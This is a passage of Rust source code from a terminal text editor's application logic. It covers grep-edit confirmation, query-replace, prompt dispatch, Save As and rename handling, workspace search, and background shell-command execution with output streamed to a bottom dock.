            let rel = self.root_relative(&path);
            for n in &rewrite.drifted {
                self.messages
                    .warn(t!("msg.wgrep_line_drifted", path = rel.as_str(), line = n).to_string());
            }
            drifted = drifted.plus(rewrite.drifted.len());
            if rewrite.applied.is_empty() {
                continue;
            }
            for change in changes.iter().filter(|c| rewrite.applied.contains(&c.line)) {
                pending_edits.push((path.clone(), change.line, change.new_text.clone()));
            }
            let applied = rewrite.applied.len();
            lines.push(format!("{rel} ({applied})"));
            review.push(applied, &content);
            plan.push((path, rewrite.content));
            edited = edited.plus(applied);
        }
        if drifted > 0 {
            self.status = t!("status.wgrep_drifted", count = drifted).to_string();
        }
        if plan.is_empty() {
            if drifted == 0 && only.is_none() {
                self.status = t!("status.wgrep_no_changes").into();
            }
            return false;
        }
        self.wgrep_pending_edits = pending_edits;
        self.wgrep_confirm = Some(ReplaceConfirm {
            plan,
            replaced: edited,
            lines,
            scroll: 0,
        });
        self.wgrep_review = Some(review);
        true
    }

    /// Write a confirmed `wgrep_confirm` plan to disk (each file only while
    /// it still holds the previewed text, see [`App::apply_reviewed`]), sync
    /// any open tabs on those paths, re-baseline the edited lines so saving
    /// again without further edits does nothing, and offer the files that
    /// changed since the preview again.
    fn apply_wgrep_confirm(&mut self) {
        let Some(wc) = self.wgrep_confirm.take() else {
            return;
        };
        let Some(review) = self.wgrep_review.take() else {
            return;
        };
        let applied = self.apply_reviewed(&wc.plan, &review);
        let files = applied.files.len();
        let pending = std::mem::take(&mut self.wgrep_pending_edits);
        let edited = pending.iter().filter(|(p, ..)| applied.changed(p)).count();
        if let Some(baseline) = self.wgrep_baseline.as_mut() {
            for (path, line, text) in pending.iter().filter(|(p, ..)| applied.changed(p)) {
                if let Some(b) = baseline
                    .iter_mut()
                    .find(|b| &b.path == path && b.line == *line)
                {
                    b.text.clone_from(text);
                }
            }
        }
        let note = t!("status.wgrep_applied", edited = edited, files = files).to_string();
        self.status.clone_from(&note);
        self.messages.info(note);
        self.refresh_conflicted(review.origin, &applied.conflicted);
    }

    /// Handle a key in the wgrep apply-and-confirm step: `y`/Enter applies,
    /// `n`/Esc cancels, arrows scroll the file list. Mirrors
    /// [`App::replace_confirm_key`] exactly, over the sibling field.
    fn wgrep_confirm_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Char('y' | 'Y') | KeyCode::Enter => self.apply_wgrep_confirm(),
            KeyCode::Char('n' | 'N') | KeyCode::Esc => {
                self.wgrep_confirm = None;
                self.wgrep_review = None;
            }
            KeyCode::Up => {
                if let Some(wc) = self.wgrep_confirm.as_mut() {
                    wc.scroll = wc.scroll.minus(1);
                }
            }
            KeyCode::Down => {
                if let Some(wc) = self.wgrep_confirm.as_mut() {
                    wc.scroll = wc.scroll.plus(1).min(wc.lines.len().minus(1));
                }
            }
            _ => {}
        }
    }

    /// Close the project-search panel and jump to the selected hit, recorded as a navigation
    /// jump.
    fn open_selected_hit(&mut self) {
        let target = self.workspace_search.as_ref().and_then(|p| {
            let hit = p.selected_hit()?;
            let origin = self.lsp_row_origin(p.selected, hit);
            Some((hit.path.clone(), hit.line, hit.col, origin))
        });
        if let Some((path, line, col, origin)) = target {
            self.remember_workspace_search();
            self.workspace_search = None;
            self.lsp_row_origins.clear();
            self.with_jump(|s| {
                let opened = s.open_target(&path);
                s.focus = Focus::Editor;
                if !opened {
                    return;
                }
                // T795: a protocol position converts against the buffer
                // just opened, in the encoding of the server that sent it.
                if let Some(o) = origin {
                    s.goto_lsp_position(o.line, o.character, o.encoding);
                } else {
                    let area = s.editor_view();
                    s.editor.goto(line, Some(col), area);
                }
            });
        }
    }

    // ----- interactive query-replace -------------------------------------

    /// Start interactive query-replace (y/n/!/q) from the Find box: compile the pattern, close
    /// the Find box and highlight the first match at or after the cursor, or report that there
    /// is none.
    fn begin_query_replace(&mut self) {
        let Some(sb) = self.search.as_mut() else {
            return;
        };
        let Some(pat) = sb.pattern() else {
            sb.status = t!("status.type_to_find").into();
            return;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                sb.status = t!("msg.bad_regex", error = e).to_string();
                return;
            }
        };
        let template = if sb.flags.contains(SearchFlags::REGEX) {
            crate::find_panel::unescape(&sb.replace)
        } else {
            sb.replace.clone()
        };
        let regex = sb.flags.contains(SearchFlags::REGEX);
        let label = sb.query.clone();
        self.search = None;
        self.ex_confirm = None;

        let area = self.editor_view();
        let found = {
            let Some(t) = self.editor.active_tab_mut() else {
                return;
            };
            let from = t.editor.get_cursor();
            match next_match_from(t, &re, from) {
                Some((cs, ce)) => {
                    highlight_match(t, cs, ce, area);
                    Some((cs, ce))
                }
                None => None,
            }
        };
        match found {
            Some(current) => {
                self.query_replace = Some(QueryReplace {
                    re,
                    template,
                    regex,
                    current,
                    replaced: 0,
                    label,
                });
                self.status = t!("status.qr_keys").into();
            }
            None => self.status = t!("status.qr_no_matches").into(),
        }
    }

    /// Map a key in the query-replace session to its decision: `y`/Space replaces, `n`/Delete
    /// skips, `!` replaces all remaining, `q`/Esc/Enter quits. Other keys are ignored.
    fn qr_key(&mut self, key: KeyEvent) {
        let decision = match key.code {
            KeyCode::Char('y' | 'Y' | ' ') => Decision::Replace,
            KeyCode::Char('n' | 'N') | KeyCode::Delete => Decision::Skip,
            KeyCode::Char('!') => Decision::ReplaceRest,
            KeyCode::Char('q' | 'Q') | KeyCode::Esc | KeyCode::Enter => Decision::Quit,
            _ => return,
        };
        self.qr_apply(decision);
    }

    /// Apply one query-replace `decision` to the highlighted match and advance to the next;
    /// ends the session (with a count) when no match remains or the user quit.
    fn qr_apply(&mut self, decision: Decision) {
        if self.ex_confirm_apply(decision) {
            return;
        }
        let area = self.editor_view();
        let Some(qr) = self.query_replace.as_mut() else {
            return;
        };
        let (cs, ce) = qr.current;
        let mut replaced = qr.replaced;
        let Some(t) = self.editor.active_tab_mut() else {
            return;
        };
        let next = match decision {
            Decision::Quit => {
                t.editor.remove_marks();
                t.editor.set_selection(None);
                None
            }
            Decision::Skip => {
                t.editor.remove_marks();
                next_match_from(t, &qr.re, ce)
            }
            Decision::Replace => {
                let resume = do_replace(t, &qr.re, qr.regex, &qr.template, (cs, ce));
                replaced = replaced.plus(1);
                t.dirty = true;
                t.preview = false;
                t.editor.remove_marks();
                next_match_from(t, &qr.re, resume)
            }
            Decision::ReplaceRest => {
                let mut cur = (cs, ce);
                // Safety valve: a pattern that matches the empty string must not loop
                // forever; real buffers never come near a million replacements.
                let mut guard = 0usize;
                loop {
                    let resume = do_replace(t, &qr.re, qr.regex, &qr.template, cur);
                    replaced = replaced.plus(1);
                    guard = guard.plus(1);
                    if guard > 1_000_000 {
                        break;
                    }
                    match next_match_from(t, &qr.re, resume) {
                        // Only continue when the next match starts at or after where the
                        // previous replacement ended; otherwise (an overlapping or
                        // backwards match) stop rather than replace the same text twice.
                        Some(m) if m.0 >= resume => cur = m,
                        _ => break,
                    }
                }
                t.dirty = true;
                t.preview = false;
                t.editor.remove_marks();
                t.editor.set_selection(None);
                None
            }
        };
        if let Some((ns, ne)) = next {
            highlight_match(t, ns, ne, area);
        }

        if let Some(current) = next {
            qr.current = current;
            qr.replaced = replaced;
        } else {
            self.query_replace = None;
            self.status = t!("status.qr_replaced", count = replaced).to_string();
        }
    }

    // ----- prompt (Open / Save As) ---------------------------------------

    /// Handle a key in the single-line text prompt used by Open, Save As, rename and many other
    /// actions: Esc cancels, Enter submits (Alt+Enter inserts a newline in the multi-line
    /// prompts), other keys edit the input.
    fn prompt_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Esc => {
                self.prompt = None;
                #[cfg(feature = "script")]
                {
                    self.pending_script_prompt = None;
                }
                self.pending_rebind_action_id = None;
            }
            // Alt+Enter inserts a newline in the multi-line git-commit prompt;
            // plain Enter still submits.
            KeyCode::Enter if Self::alt(&key) => {
                if let Some(p) = self.prompt.as_mut()
                    && matches!(
                        p.kind,
                        PromptKind::GitCommit
                            | PromptKind::OrgCaptureField
                            | PromptKind::OrgCaptureReview
                            | PromptKind::OrgCloseNote
                    )
                {
                    p.input.push('\n');
                }
            }
            KeyCode::Enter => self.accept_prompt(),
            KeyCode::Backspace => {
                if let Some(p) = self.prompt.as_mut() {
                    p.input.pop();
                }
            }
            // Alt+C / Alt+R toggle case / regex for the workspace→dock search.
            KeyCode::Char(c) if Self::alt(&key) => {
                if let Some(p) = self.prompt.as_mut()
                    && matches!(p.kind, PromptKind::SearchToDock)
                {
                    match c.to_ascii_lowercase() {
                        'c' => p.case_sensitive = !p.case_sensitive,
                        'r' => p.regex = !p.regex,
                        _ => {}
                    }
                }
            }
            // A Ctrl chord is a command, never text: Ctrl+U used to type a
            // literal "u". (Ctrl+Alt is AltGr on some layouts, which types.)
            KeyCode::Char(_) if Self::ctrl(&key) && !Self::alt(&key) => {}
            // The bookmark prompts take one key and answer at once (T936).
            KeyCode::Char(c)
                if self.prompt.as_ref().is_some_and(|p| {
                    matches!(
                        p.kind,
                        PromptKind::BookmarkMnemonic | PromptKind::BookmarkGoto
                    )
                }) =>
            {
                if let Some(p) = self.prompt.as_mut() {
                    p.input = c.to_string();
                }
                self.accept_prompt();
            }
            KeyCode::Char(c) => {
                if let Some(p) = self.prompt.as_mut() {
                    p.input.push(c);
                }
            }
            _ => {}
        }
    }

    /// Dispatch a submitted [`Prompt`] to its kind's handler — one match arm
    /// (or grouped arms sharing a handler) per [`PromptKind`], so the line
    /// count grows with the variant count, not with any one prompt's logic.
    #[allow(
        clippy::too_many_lines,
        reason = "one match arm per PromptKind, so length tracks the variant count"
    )]
    fn accept_prompt(&mut self) {
        let Some(prompt) = self.prompt.take() else {
            return;
        };
        match prompt.kind {
            PromptKind::OpenRemote => self.open_remote(&prompt.input),
            PromptKind::Open | PromptKind::SaveAs => {
                self.accept_file_prompt(prompt.kind, prompt.input.trim());
            }
            PromptKind::OpenLargeFile => {
                let raw = prompt.input.trim();
                if !raw.is_empty() {
                    let path = self.resolve(raw);
                    self.open_large_file_viewer(&path);
                }
            }
            PromptKind::PdfGoToPage => self.pdf_go_to_page(&prompt.input),
            PromptKind::BookmarkMnemonic | PromptKind::BookmarkGoto => {
                self.accept_bookmark_prompt(prompt.kind, &prompt.input);
            }
            PromptKind::Rename => self.rename_file(&prompt.input),
            PromptKind::RunCommand => self.run_command(&prompt.input),
            PromptKind::CoworkHost
            | PromptKind::CoworkJoin
            | PromptKind::CoworkPermission
            | PromptKind::CoworkConsent
            | PromptKind::CoworkFollow
            | PromptKind::CoworkMute
            | PromptKind::CoworkRemove => self.accept_cowork_prompt(prompt.kind, &prompt.input),
            PromptKind::PipeSelection => self.pipe_selection(&prompt.input, true),
            PromptKind::SelectRegexInSelection => self.select_regex_in_selection(&prompt.input),
            PromptKind::InsertCommandOutput => self.pipe_selection(&prompt.input, false),
            PromptKind::Script => self.accept_script_prompt(&prompt.input),
            PromptKind::RebindKey => self.accept_rebind_key(prompt.input.trim()),
            PromptKind::ThemeSaveAs => self.save_theme_as(prompt.input.trim()),
            #[cfg(feature = "http")]
            PromptKind::Hl7Send => self.accept_hl7_send(prompt.input.trim()),
            PromptKind::SnippetPrefixFromSelection => {
                self.save_snippet_from_selection(prompt.input.trim());
            }
            PromptKind::SearchToDock => {
                self.search_workspace_to_dock(&prompt.input, prompt.case_sensitive, prompt.regex);
            }
            #[cfg(feature = "git")]
            PromptKind::GitCommit => self.git_commit(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitNewBranch => self.git_create_branch(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitClone => self.git_clone(&prompt.input),
            #[cfg(feature = "jj")]
            PromptKind::JjClone
            | PromptKind::JjDescribe
            | PromptKind::JjCommit
            | PromptKind::JjEdit
            | PromptKind::JjRebase
            | PromptKind::JjBookmarkCreate
            | PromptKind::JjBookmarkSet
            | PromptKind::JjBookmarkDelete => {
                self.accept_jj_prompt(prompt.kind, &prompt.input);
            }
            #[cfg(not(feature = "jj"))]
            PromptKind::JjClone
            | PromptKind::JjDescribe
            | PromptKind::JjCommit
            | PromptKind::JjEdit
            | PromptKind::JjRebase
            | PromptKind::JjBookmarkCreate
            | PromptKind::JjBookmarkSet
            | PromptKind::JjBookmarkDelete => {}
            #[cfg(feature = "git")]
            PromptKind::GitEditDescription => self.git_edit_description(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitDeleteBranch => self.git_delete_branch(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitGrep => self.git_grep(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitOpenAtRevision => self.git_open_at_revision(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitWorktreeAdd => self.git_worktree_add(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitReview => self.open_review(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitReviewComment => self.accept_review_comment(&prompt.input),
            #[cfg(feature = "git")]
            PromptKind::GitRebaseBase => self.git_rebase_begin(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitRebaseReword => self.git_rebase_reword(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitCherryPickFrom => self.git_cherry_pick_from(prompt.input.trim()),
            #[cfg(feature = "git")]
            PromptKind::GitChangelistNew => self.changelist_create(&prompt.input),
            #[cfg(not(feature = "git"))]
            PromptKind::GitCommit
            | PromptKind::GitNewBranch
            | PromptKind::GitClone
            | PromptKind::GitEditDescription
            | PromptKind::GitDeleteBranch
            | PromptKind::GitGrep
            | PromptKind::GitOpenAtRevision
            | PromptKind::GitReview
            | PromptKind::GitReviewComment
            | PromptKind::GitWorktreeAdd
            | PromptKind::GitRebaseBase
            | PromptKind::GitRebaseReword
            | PromptKind::GitCherryPickFrom
            | PromptKind::GitChangelistNew => {}
            PromptKind::WorkspaceSymbol => {
                if let Some(path) = self.active_path()
                    && self.lsp.handles(&path)
                {
                    self.lsp
                        .request_workspace_symbols(&path, prompt.input.trim());
                }
            }
            PromptKind::LspRename => {
                let new_name = prompt.input.trim().to_string();
                if let Some((path, line, character)) = self.rename_at.take()
                    && !new_name.is_empty()
                {
                    self.lsp.request_rename(&path, line, character, &new_name);
                }
            }
            PromptKind::LinkedEdit => self.apply_linked_edit(&prompt.input),
            #[cfg(feature = "ai")]
            PromptKind::AiInstruction => self.submit_ai_instruction(&prompt.input),
            #[cfg(not(feature = "ai"))]
            PromptKind::AiInstruction => {}
            #[cfg(feature = "ai")]
            PromptKind::AcpPrompt => self.submit_acp_prompt(&prompt.input),
            #[cfg(feature = "ai")]
            PromptKind::AcpPermission => self.submit_acp_permission(&prompt.input),
            #[cfg(feature = "ai")]
            PromptKind::AcpAgent => self.submit_acp_agent(&prompt.input),
            #[cfg(not(feature = "ai"))]
            PromptKind::AcpPrompt | PromptKind::AcpPermission | PromptKind::AcpAgent => {}
            PromptKind::ExplorerInclude => {
                let exclude = self.explorer.exclude_filter.clone();
                self.explorer.set_filter(prompt.input.trim(), &exclude);
            }
            PromptKind::ExplorerExclude => {
                let include = self.explorer.include_filter.clone();
                self.explorer.set_filter(&include, prompt.input.trim());
            }
            PromptKind::CompareFile => self.open_diff_with(prompt.input.trim()),
            PromptKind::ImJoin => self.im_join(&prompt.input),
            PromptKind::ImDirect => {
                self.im_direct(&prompt.input);
            }
            PromptKind::ImComment => self.im_comment(&prompt.input),
            PromptKind::InsertFile => self.insert_file_at_cursor(prompt.input.trim()),
            PromptKind::LoadCoverageFile => self.load_coverage_file(prompt.input.trim()),
            PromptKind::ExportSettings => self.export_settings(prompt.input.trim()),
            PromptKind::ImportSettings => self.import_settings(prompt.input.trim()),
            PromptKind::StructuralPattern => self.accept_structural_pattern(&prompt.input),
            PromptKind::StructuralReplacement => self.accept_structural_replacement(&prompt.input),
            PromptKind::FhirRequest => self.fhir_send(&prompt.input),
            PromptKind::ProjectCommand => self.accept_project_command_prompt(&prompt.input),
            PromptKind::OrgSchedule
            | PromptKind::OrgDeadline
            | PromptKind::OrgSparseMatch
            | PromptKind::OrgLinkTarget
            | PromptKind::OrgLinkDesc
            | PromptKind::OrgSetTags
            | PromptKind::OrgSetProperty
            | PromptKind::OrgTableSort
            | PromptKind::OrgColumnsInsertColumn
            | PromptKind::OrgColumnsInsertDblock => {
                self.accept_org_prompt(prompt.kind, prompt.input.trim());
            }
            PromptKind::SaveMacro => self.save_macro(prompt.input.trim()),
            PromptKind::LocalHistoryLabel => self.local_history_label(prompt.input.trim()),
            // A closing note may be empty (DONE + CLOSED, no LOGBOOK entry).
            PromptKind::OrgCloseNote => self.org_close_note(prompt.input.trim()),
            PromptKind::OrgAgendaMatch | PromptKind::OrgAgendaSearch => {
                self.accept_org_agenda_prompt(prompt.kind, prompt.input.trim());
            }
            PromptKind::OrgCaptureField
            | PromptKind::OrgCaptureReview
            | PromptKind::RoamFind
            | PromptKind::RoamInsert
            | PromptKind::RoamCapture
            | PromptKind::RoamDailyCapture
            | PromptKind::RoamDailyDate
            | PromptKind::RoamTag
            | PromptKind::RoamAlias
            | PromptKind::RoamRef
            | PromptKind::NodeTransclusion
            | PromptKind::WorkspaceOpen
            | PromptKind::WorkspaceSave
            | PromptKind::WorkspaceAddFolder
            | PromptKind::GotoParagraph
            | PromptKind::GotoSection
            | PromptKind::GotoSentence
            | PromptKind::GotoWord
            | PromptKind::GotoPercent
            | PromptKind::GotoByte => {
                self.accept_roam_prompt(prompt.kind, prompt.input.trim());
            }
            PromptKind::DebugRepl
            | PromptKind::DebugWatch
            | PromptKind::DebugBreakpointCondition
            | PromptKind::DebugBreakpointHit
            | PromptKind::DebugBreakpointLog
            | PromptKind::DebugSetVariable
            | PromptKind::DebugFunctionBreakpoint
            | PromptKind::DebugInstructionBreakpoint => {
                self.accept_debug_prompt(prompt.kind, prompt.input.trim());
            }
        }
    }

    /// Handle a completed open/save-as file prompt (`raw` is the trimmed input).
    /// Grouped out of [`App::accept_prompt`] to keep it within the line limit.
    fn accept_file_prompt(&mut self, kind: PromptKind, raw: &str) {
        match kind {
            PromptKind::Open => {
                let (path, target) = palette::parse_path_target(raw);
                if path.is_empty() {
                    return;
                }
                let path = self.resolve(&path);
                self.with_jump(|s| {
                    if s.open_target(&path)
                        && let Some((line, col)) = target
                    {
                        let area = s.editor_view();
                        s.editor.goto(line, Some(col), area);
                    }
                    s.focus = Focus::Editor;
                });
            }
            PromptKind::SaveAs => {
                if raw.is_empty() {
                    return;
                }
                let path = self.resolve(raw);
                self.request_save_as(path);
            }
            _ => {}
        }
    }

    /// Save As to `path`, guarding the target first (T654): a dangling
    /// symlink is refused (writing would create a file wherever it points),
    /// and an existing file other than the buffer's own asks for a y/n
    /// overwrite confirmation instead of being replaced silently.
    fn request_save_as(&mut self, path: PathBuf) {
        let auth = crate::authority::current();
        let is_link = auth.symlink_metadata(&path).is_ok_and(|m| m.is_symlink());
        if is_link && !auth.exists(&path) {
            self.messages
                .error(t!("msg.save_as_dangling_symlink", path = path.display()).to_string());
            return;
        }
        let own = self.editor.active_tab().and_then(|t| t.path.clone());
        let same = own.is_some_and(|o| {
            auth.canonicalize(&path)
                .is_ok_and(|c| c == auth.canonicalize(&o).unwrap_or(o))
        });
        if (is_link || auth.exists(&path)) && !same {
            self.save_as_overwrite = Some(path.clone());
            self.confirm = Some(Confirm {
                message: t!("confirm.save_as_overwrite", path = path.display()).to_string(),
                paths: vec![path],
                // Answered by the `save_as_overwrite` branch of `confirm_key`,
                // which runs before the kind is looked at.
                kind: ConfirmKind::Delete,
            });
            return;
        }
        self.save_active_as_now(path);
    }

    /// Write the active buffer to `path` and adopt it as the buffer's path.
    fn save_active_as_now(&mut self, path: PathBuf) {
        let opts = self.save_options();
        let prior = self.editor.active_tab().and_then(|t| t.path.clone());
        match self.editor.save_active_as(path, opts) {
            Ok(p) => {
                self.status = t!("status.saved", path = p.display()).to_string();
                // Saved under its new name: drop the backup kept under the
                // old one, or under its untitled session id (T629).
                self.drop_active_backup(prior);
                self.explorer.rebuild();
            }
            Err(e) => self
                .messages
                .error(t!("msg.save_failed", error = e).to_string()),
        }
    }

    /// Search every workspace file for `query` and list the hits in the bottom dock
    /// as `relpath:line:col: text` lines, which are click-to-jump. `regex` treats
    /// the query as a regular expression (else literal); `case_sensitive` matches
    /// case exactly. Shows the dock.
    fn search_workspace_to_dock(&mut self, query: &str, case_sensitive: bool, regex: bool) {
        let query = query.trim();
        if query.is_empty() {
            return;
        }
        self.build_file_index();
        let core = if regex {
            query.to_string()
        } else {
            regex::escape(query)
        };
        let pat = if case_sensitive {
            core
        } else {
            format!("(?i){core}")
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                self.visible.set(Visible::BOTTOM_DOCK, true);
                self.settings.panels.show_bottom_dock = true;
                self.bottom_dock.push(format!("[bad regex: {e}]"));
                self.status = t!("msg.bad_regex", error = e).to_string();
                return;
            }
        };
        self.visible.set(Visible::BOTTOM_DOCK, true);
        self.settings.panels.show_bottom_dock = true;
        self.bottom_dock.push(format!("$ search \"{query}\""));
        let query = remote_search::buffers_query(ToolQuery::search(query, regex, case_sensitive));
        let mut count = 0usize;
        let mut files = remote_search::FileCount::default();
        let mut out = Vec::new();
        self.scan_index(&query, remote_search::Source::Buffers, &|_| true, |line| {
            files.enter(line.path);
            let Some((start, _)) = crate::find_panel::next_match(line.text, &re, 0) else {
                return ControlFlow::Continue(());
            };
            files.hit();
            count = count.plus(1);
            let clipped: String = line.text.trim_start().chars().take(120).collect();
            out.push(format!(
                "{}:{}:{}: {clipped}",
                line.rel,
                line.number,
                start.plus(1)
            ));
            if count >= 5000 {
                ControlFlow::Break(())
            } else {
                ControlFlow::Continue(())
            }
        });
        let files = files.total();
        for line in out {
            self.bottom_dock.push(line);
        }
        self.bottom_dock
            .push(format!("[{count} matches in {files} files]"));
        self.status = t!("status.matches_in_files", count = count, files = files).to_string();
    }

    /// Open the rename prompt for the active file, seeded with its current name.
    fn open_rename_prompt(&mut self) {
        let Some(cur) = self.editor.active_tab().and_then(|t| t.path.clone()) else {
            self.status = t!("status.rename_no_file").to_string();
            return;
        };
        let name = cur
            .file_name()
            .map_or_default(|s| s.to_string_lossy().into_owned());
        self.prompt =
            Some(Prompt::new(PromptKind::Rename, t!("prompt.rename").to_string()).with_input(name));
    }

    /// Rename the active file on disk to `input`. A bare name stays in the same
    /// directory; a value containing `/` is resolved against the workspace root.
    /// Updates the active tab's path and refreshes the explorer and git state.
    fn rename_file(&mut self, input: &str) {
        let raw = input.trim();
        if raw.is_empty() {
            return;
        }
        let Some(cur) = self.editor.active_tab().and_then(|t| t.path.clone()) else {
            self.status = t!("status.rename_no_file").to_string();
            return;
        };
        let new_path = if raw.contains('/') {
            self.resolve(raw)
        } else {
            cur.parent()
                .map_or_else(|| PathBuf::from(raw), |d| d.join(raw))
        };
        if new_path == cur {
            return;
        }
        let auth = crate::authority::current();
        if auth.exists(&new_path) {
            self.status = t!("status.rename_exists", name = new_path.display()).to_string();
            return;
        }
        // T623: servers may want to rewrite imports first; the rename itself
        // happens once they answer (or `RENAME_WAIT` runs out).
        let groups = [(
            FileOp::Rename,
            vec![FileOpItem::renamed(&cur, &new_path, cur.is_dir())],
        )];
        if self.ask_servers_before(&groups) {
            self.hold_file_op(lsp_file_ops::FileOpCont::Rename {
                old: cur,
                new: new_path,
            });
            return;
        }
        self.finish_rename(&cur, &new_path);
    }

    /// Perform the on-disk rename of `cur` to `new_path`, repoint the tab that
    /// has it open, and tell language servers (T623: `didRenameFiles`).
    fn finish_rename(&mut self, cur: &Path, new_path: &Path) {
        let auth = crate::authority::current();
        match auth.rename(cur, new_path) {
            Ok(()) => {
                if let Some(t) = self
                    .editor
                    .tabs
                    .iter_mut()
                    .find(|t| t.path.as_deref() == Some(cur))
                {
                    t.path = Some(new_path.to_path_buf());
                }
                self.lsp.did_close(cur);
                self.lsp_synced.remove(cur);
                self.announce_file_ops(&[(
                    FileOp::Rename,
                    vec![FileOpItem::renamed(cur, new_path, new_path.is_dir())],
                )]);
                self.status = t!("status.renamed", path = new_path.display()).to_string();
                self.explorer.rebuild();
                self.request_git_refresh();
            }
            Err(e) => self.messages.error(
                t!(
                    "msg.rename_failed",
                    old = cur.display(),
                    new = new_path.display(),
                    error = e
                )
                .to_string(),
            ),
        }
    }

    /// Run `cmd` in the workspace root. See [`App::run_command_in`], which
    /// this delegates to — the one async pipeline every command-running
    /// action funnels through.
    fn run_command(&mut self, cmd: &str) {
        let root = self.root.clone();
        self.run_command_in(&root, cmd);
    }

    /// Run a shell command in `dir` (the workspace root for every caller
    /// except `project.subproject.*`, which runs at the nearest subproject's
    /// directory), streaming its output (stdout and stderr merged) into the
    /// bottom dock, which is shown. The command runs in a background
    /// thread; [`App::poll_command`] drains its output each frame and
    /// [`App::cancel_command`] kills it.
    #[expect(
        clippy::expect_used,
        reason = "stdout was configured as piped when the child was spawned"
    )]
    fn run_command_in(&mut self, dir: &Path, cmd: &str) {
        // Taken first, so a matcher set for a run that never starts cannot
        // leak into the next one (T632).
        let matcher = self.pending_matcher.take();
        let cmd = cmd.trim();
        if cmd.is_empty() {
            return;
        }
        if self.running_command.is_some() {
            self.status = t!("status.command_busy").to_string();
            return;
        }
        self.visible.set(Visible::BOTTOM_DOCK, true);
        self.settings.panels.show_bottom_dock = true;
        self.bottom_dock.push(format!("$ {cmd}"));

        // Merge the whole command's stderr into stdout so one pipe carries
        // both: `{ … ; } 2>&1` groups a `;`/`&&`-chained POSIX command so the
        // redirect covers all of it, not just its last stage; `cmd.exe` has
        // no `{ }` but its own `( … )` grouping does the same job (T547).
        let script = if crate::authority::current().shell_is_posix() {
            format!("{{ {cmd} ; }} 2>&1")
        } else {
            format!("({cmd}) 2>&1")
        };
        // Explicitly closed rather than inherited: a background command has
        // no business reading from vix's own stdin (the terminal device vix
        // itself is reading raw input from) (T547).
        let spawned = spawn_shell(&script, dir, true).map(|mut child| {
            let stdout = child.stdout.take().expect("piped stdout");
            (child, stdout)
        });
        self.attach_command(cmd, spawned);
        if self.running_command.is_some() {
            self.begin_task_scan(dir, matcher);
        }
    }

    /// Run `program` with `args` in the workspace root, **without a shell**
    /// (T569): each argument reaches the program as exactly one argv element, so
    /// no quoting is needed and no metacharacter in a user-typed URL, revision
    /// or message is interpreted. Output streams to the bottom dock the same way
    /// as [`App::run_command_in`], with stderr merged into the same pipe.
    #[cfg(any(feature = "git", feature = "jj", feature = "oc"))]
    fn run_argv(&mut self, program: &str, args: &[&str]) {
        let root = self.root.clone();
        self.run_argv_in(&root, program, args);
    }

    /// [`App::run_argv`] in `dir`.
    #[cfg(any(feature = "git", feature = "jj", feature = "oc"))]
    fn run_argv_in(&mut self, dir: &Path, program: &str, args: &[&str]) {
        if self.running_command.is_some() {
            self.status = t!("status.command_busy").to_string();
            return;
        }
        let label = std::iter::once(program)
            .chain(args.iter().copied())
            .collect::<Vec<_>>()
            .join(" ");
        self.visible.set(Visible::BOTTOM_DOCK, true);
        self.settings.panels.show_bottom_dock = true;
        self.bottom_dock.push(format!("$ {label}"));
        let spawned = spawn_argv(program, args, dir);
        self.attach_command(&label, spawned);
    }

    /// Start streaming a spawned command's merged output into the bottom dock:
    /// report a spawn failure, or hand `reader` to a thread that sends each line
    /// and then the exit code, and record the [`RunningCommand`].
    fn attach_command<R: std::io::Read + Send + 'static>(
        &mut self,
        label: &str,
        spawned: std::io::Result<(std::process::Child, R)>,
    ) {
        let (child, stdout) = match spawned {
            Ok(c) => c,
            Err(e) => {
                self.bottom_dock.push(format!("[error: {e}]"));
                self.messages
                    .error(t!("msg.command_failed", error = e).to_string());
                return;
            }
        };
        let child = std::sync::Arc::new(std::sync::Mutex::new(child));
        let (tx, rx) = std::sync::mpsc::channel();
        let reader_child = std::sync::Arc::clone(&child);
        std::thread::spawn(move || {
            use std::io::BufRead;
            let reader = std::io::BufReader::new(stdout);
            for line in reader.lines().map_while(Result::ok) {
                if tx.send(CmdMsg::Line(line)).is_err() {
                    return; // the app dropped the receiver
                }
            }
            // Pipe closed: the process is finishing. Reap it for the exit code,
            // but NEVER hold the lock across a blocking `wait()` — a cancel on the
            // UI thread takes the same lock to `kill()`, and if a process closed
            // its stdout while still alive, a blocking `wait()` would hold the
            // lock forever and deadlock cancellation. Poll with `try_wait`,
            // releasing the lock between polls, and recover from poisoning so one
            // panicked thread can't take the UI thread down with it.
            let code = loop {
                let status = reader_child
                    .lock()
                    .unwrap_or_else(std::sync::PoisonError::into_inner)
                    .try_wait();
                match status {
                    Ok(Some(s)) => break s.code(),
                    Ok(None) => std::thread::sleep(std::time::Duration::from_millis(25)),
                    Err(_) => break None,
                }
            };
            let _ = tx.send(CmdMsg::Done(code));
        });
        self.running_command = Some(RunningCommand {
            rx,
            child,
            label: label.to_string(),
            temp: None,
        });
    }

    /// Drain any streamed command output into the bottom dock. Called once per
    /// event-loop iteration; cheap when no command is running. Capped per tick
    /// so a noisy command cannot starve keyboard input or rendering.
    pub fn poll_command(&mut self) {
        const MAX_MSGS_PER_TICK: usize = 512;
        let msgs: Vec<CmdMsg> = {
            let Some(rc) = self.running_command.as_ref() else {
                return;
            };
            let mut v = Vec::new();
            while v.len() < MAX_MSGS_PER_TICK {
                match rc.rx.try_recv() {
                    Ok(m) => v.push(m),
                    Err(_) => break,
                }
            }
            v
        };
        let mut done = false;
        let mut exit_code = 0;
        for msg in msgs {
            match msg {
                CmdMsg::Line(l) => {
                    if self.flags.contains(AppFlags::TEST_CAPTURE) {
                        self.test_buffer.push(l.clone());
                    }
                    if is_auth_failure_line(&l) {
                        self.status = t!("status.vcs_auth_needed").to_string();
                    }
                    self.scan_task_line(&l);
                    self.capture_debug_build_line(&l);
                    self.bottom_dock.push(l);
                }
